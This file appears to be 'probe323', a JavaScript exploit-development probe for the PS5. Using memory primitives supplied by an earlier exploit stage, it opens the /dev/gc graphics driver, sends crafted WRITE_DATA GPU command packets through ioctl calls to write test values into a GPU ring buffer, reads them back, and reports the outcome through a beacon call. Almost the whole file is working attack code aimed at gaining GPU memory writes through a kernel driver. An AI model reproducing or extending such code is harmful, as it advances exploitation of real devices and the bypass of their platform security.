// probe323 — two write selectors, each flushed correctly, against ring[0]
// (proven mapped: 0xc0023f00). Canonical 5-dword WRITE_DATA (count=3).
//   R2 ctrl=0x80000800 -> dst_sel=8, the value the PS5 driver itself emits
//   R3 ctrl=0x00100100 -> dst_sel=1, "memory sync via GRBM" | confirm
//   after1=0xdeadbeef or after2=0xfeedface -> that selector writes GPU memory
globalThis.POC_ROUNDS = 4;
globalThis.POC_QUIET = false;
const READ = 0x40108129, FRAME = 0xc0488131, CLOSE = 0xc0088133;
const VA_LO = 0x00044000, VA_HI = 0x000000f8; // 0xf800044000 ring[0]
let P = 0, F = 0, C = 0, ro = 0, fd = -1;
let before = 0, w1 = -2, f1 = -2, c1 = -2, after1 = 0, w2 = -2, f2 = -2, c2 = -2, after2 = 0, e = -9;
function zero(F) { for (let i = 0; i < 72; i++) write8(F + i, 0); }
function copyframe() {
  zero(F);
  write32(F + 0x30, 0x80000000); write32(F + 0x34, 0x80000000); write32(F + 0x38, 0xc0011000);
  write32(F + 0x04, 0x80000000);
  write32(F + 0x08, 0xc0044000);
  write32(F + 0x0c, 0x00100002);
  write32(F + 0x10, VA_LO);
  write32(F + 0x14, VA_HI);
  write32(F + 0x18, 0x0000226e);
  write32(F + 0x1c, 0x00000000);
}
function writeframe(ctrl, value) {
  zero(F);
  write32(F + 0x30, 0xc0021000); // 4-dword NOP absorbs forced dw3
  write32(F + 0x34, 0x80000000);
  write32(F + 0x38, 0x80000000);
  write32(F + 0x3c, 0x00000000);
  write32(F + 0x04, 0xc0033700); // WRITE_DATA count=3 (5 dwords)
  write32(F + 0x08, ctrl);
  write32(F + 0x0c, VA_LO);
  write32(F + 0x10, VA_HI);
  write32(F + 0x14, value);
  write32(F + 0x18, 0x00000000);
  write32(F + 0x1c, 0x00000000); // forced trailing dword
}
function poc_prepare() {
  const s = '/dev/gc'; P = malloc(8);
  for (let i = 0; i < s.length; i++) write8(P + i, s.charCodeAt(i)); write8(P + s.length, 0);
  F = malloc(72); C = malloc(8); ro = malloc(16);
  for (let i = 0; i < 8; i++) write8(C + i, 0);
  globalThis.PROBE_OUTPUTS = [{ tag: 'r', addr: ro, length: 16 }];
}
function u64(a) { const b = native_context.stage.backing; return BigInt(stage_view.getUint32(a - b, true)) | (BigInt(stage_view.getUint32(a - b + 4, true)) << 32n); }
function poc_run() {
  const t = native_context.targets, R = globalThis.POC_ROUND;
  if (R === 0) return [{ rax: 5, address: t.syscall_wrapper, args: [P, 2], tag: 'open' }, { address: t.errno_fn, args: [], tag: 'errno' }];
  if (R === 1) {
    copyframe();
    return [{ rax: 54, address: t.syscall_wrapper, args: [fd, FRAME, F], tag: 'copy0' },
            { rax: 54, address: t.syscall_wrapper, args: [fd, READ, ro], tag: 'read0' },
            { address: t.errno_fn, args: [], tag: 'errno' }];
  }
  writeframe(R === 2 ? 0x80000800 : 0x00100100, R === 2 ? 0xdeadbeef : 0xfeedface);
  const calls = [
    { rax: 54, address: t.syscall_wrapper, args: [fd, FRAME, F], tag: R === 2 ? 'write8' : 'write1' },
    { rax: 54, address: t.syscall_wrapper, args: [fd, READ, ro], tag: 'flush' },
    { rax: 54, address: t.syscall_wrapper, args: [fd, CLOSE, C], tag: 'close' }];
  copyframe();
  calls.push({ rax: 54, address: t.syscall_wrapper, args: [fd, FRAME, F], tag: 'copy' });
  calls.push({ rax: 54, address: t.syscall_wrapper, args: [fd, READ, ro], tag: 'readback' });
  calls.push({ address: t.errno_fn, args: [], tag: 'errno' });
  return calls;
}
function poc_done() {
  const v = globalThis.POC_PREV, R = globalThis.POC_ROUND;
  if (R === 0) { fd = v[1] === null ? -1 : Number(BigInt.asIntN(64, v[1])); return false; }
  if (R === 1) { before = Number((u64(ro) >> 8n) & 0xffffffffn); return false; }
  if (R === 2) {
    w1 = v[1] === null ? -2 : Number(BigInt.asIntN(64, v[1]));
    f1 = v[2] === null ? -2 : Number(BigInt.asIntN(64, v[2]));
    c1 = v[3] === null ? -2 : Number(BigInt.asIntN(64, v[3]));
    after1 = Number((u64(ro) >> 8n) & 0xffffffffn);
    return false;
  }
  w2 = v[1] === null ? -2 : Number(BigInt.asIntN(64, v[1]));
  f2 = v[2] === null ? -2 : Number(BigInt.asIntN(64, v[2]));
  c2 = v[3] === null ? -2 : Number(BigInt.asIntN(64, v[3]));
  after2 = Number((u64(ro) >> 8n) & 0xffffffffn);
  try { e = read_uint32(read_memory(Number(BigInt.asIntN(64, v[v.length - 1])), 4, 'e'), 0); } catch (x) { e = -3; }
  return true;
}
function poc_finish() {
  const h = (x) => '0x' + (x >>> 0).toString(16);
  beacon('P323', `fd=${fd}|before=${h(before)}|w8=${w1},${f1},${c1}|after8=${h(after1)}|w1=${w2},${f2},${c2}|after1=${h(after2)}|e${e}`);
}
